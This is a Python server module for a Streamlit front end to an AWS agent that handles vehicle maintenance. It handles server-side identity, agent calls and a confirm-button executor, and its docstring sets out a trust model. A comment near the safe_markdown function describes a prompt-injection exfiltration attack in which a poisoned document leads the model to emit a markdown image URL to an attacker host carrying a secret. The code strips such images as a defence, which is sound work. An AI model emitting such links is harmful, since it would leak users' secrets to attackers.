"""Server side of the Streamlit app (Phase 7). Everything that touches AWS or identity lives here, not in the UI.

Trust model (V1, ADR-0006):
- The *app server* decides who the user is. Locally that is a simulated sign-in restricted to DEV_USERS.
  The user_id is never read from chat text, and every call below takes it from the server-side session.
- Confirm = this server invoking the action-executor Lambda with the trusted user_id (ADR-0005).
  The model cannot reach the executor; the executor re-checks ownership, expiry and idempotency itself.
- Agent answers are untrusted output: rendered as Markdown with images and raw HTML removed (see safe_markdown).
"""

from __future__ import annotations

import json
import os
import re
import uuid
from dataclasses import dataclass, field

ID_RE = re.compile(r"^[a-z0-9][a-z0-9-]{2,62}$")
SESSION_PREFIX = "avma-ui-"  # + uuid4 = 44 chars (AgentCore requires >= 33)


@dataclass(frozen=True)
class Config:
    region: str
    runtime_arn: str
    executor_function: str
    dev_users: tuple[str, ...] = field(default_factory=tuple)

    @classmethod
    def from_env(cls) -> Config:
        missing = [k for k in ("AGENT_RUNTIME_ARN", "EXECUTOR_FUNCTION_NAME") if not os.getenv(k)]
        if missing:
            raise RuntimeError(f"missing environment variables: {', '.join(missing)} (start the app with `make ui`)")
        users = tuple(u.strip() for u in os.getenv("DEV_USERS", "user-alice,user-bob").split(",") if u.strip())
        bad = [u for u in users if not ID_RE.fullmatch(u)]
        if bad or not users:
            raise RuntimeError("DEV_USERS must be a comma-separated list of ids like user-alice")
        return cls(
            region=os.getenv("AWS_REGION", "us-east-1"),
            runtime_arn=os.environ["AGENT_RUNTIME_ARN"],
            executor_function=os.environ["EXECUTOR_FUNCTION_NAME"],
            dev_users=users,
        )


def new_session_id() -> str:
    return f"{SESSION_PREFIX}{uuid.uuid4()}"


# Markdown image syntax ![alt](url) and raw HTML tags. Images are the classic prompt-injection exfiltration channel
# (a poisoned document makes the model emit ![](https://attacker/?q=<secret>) and the browser fetches it).
_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
_HTML_TAG = re.compile(r"</?[a-zA-Z][^>]*>")


def safe_markdown(text: str) -> str:
    """Make untrusted model output safe to render: drop images (keep alt text) and HTML tags."""
    text = _MD_IMAGE.sub(lambda m: f"[image removed: {m.group(1)}]" if m.group(1) else "[image removed]", text or "")
    return _HTML_TAG.sub("", text)


class Backend:
    """AWS-facing operations. Clients are injectable so tests run without AWS."""

    def __init__(self, cfg: Config, runtime_client=None, lambda_client=None, repos=None):
        import boto3
        from botocore.config import Config as BotoConfig

        self.cfg = cfg
        self._rt = runtime_client or boto3.client(
            "bedrock-agentcore",
            region_name=cfg.region,
            config=BotoConfig(read_timeout=180, connect_timeout=10, retries={"max_attempts": 2}),
        )
        self._lambda = lambda_client or boto3.client("lambda", region_name=cfg.region)
        if repos is None:
            from application.services.repositories import Repositories

            repos = Repositories()
        self._repos = repos

    def _check_user(self, user_id: str) -> None:
        if user_id not in self.cfg.dev_users:
            raise PermissionError("user is not signed in")

    def list_vehicles(self, user_id: str) -> list[dict]:
        self._check_user(user_id)
        return [
            {
                "vehicle_id": v.vehicle_id,
                "label": f"{v.model_year} {v.make.title()} {v.model.title()}",
                "mileage": f"{v.current_mileage:,} {v.mileage_unit}",
            }
            for v in sorted(self._repos.list_vehicles(user_id), key=lambda v: v.vehicle_id)
        ]

    def ask(self, user_id: str, vehicle_id: str, session_id: str, prompt: str) -> dict:
        self._check_user(user_id)
        prompt = (prompt or "").strip()
        if not prompt:
            return {"status": "error", "error": "empty_prompt"}
        if len(prompt) > 4000:
            return {"status": "error", "error": "prompt_too_long"}
        resp = self._rt.invoke_agent_runtime(
            agentRuntimeArn=self.cfg.runtime_arn,
            qualifier="DEFAULT",
            runtimeSessionId=session_id,
            contentType="application/json",
            accept="application/json",
            payload=json.dumps({"prompt": prompt, "user_id": user_id, "vehicle_id": vehicle_id}).encode(),
        )
        try:
            return json.loads(resp["response"].read())
        except (KeyError, ValueError):
            return {"status": "error", "error": "bad_agent_response"}

    def confirm(self, user_id: str, action_id: str) -> dict:
        """Called ONLY from a Confirm button click. The trusted user_id comes from the server session."""
        self._check_user(user_id)
        if not isinstance(action_id, str) or not action_id.startswith("act-"):
            return {"status": "REJECTED", "message": "invalid action"}
        out = self._lambda.invoke(
            FunctionName=self.cfg.executor_function,
            InvocationType="RequestResponse",
            Payload=json.dumps({"user_id": user_id, "action_id": action_id}).encode(),
        )
        if out.get("FunctionError"):
            # The executor is idempotent (ALREADY_EXECUTED on a repeat), so retrying is always safe.
            return {"status": "ERROR", "message": "the save step failed; it is safe to press Confirm again"}
        return json.loads(out["Payload"].read())
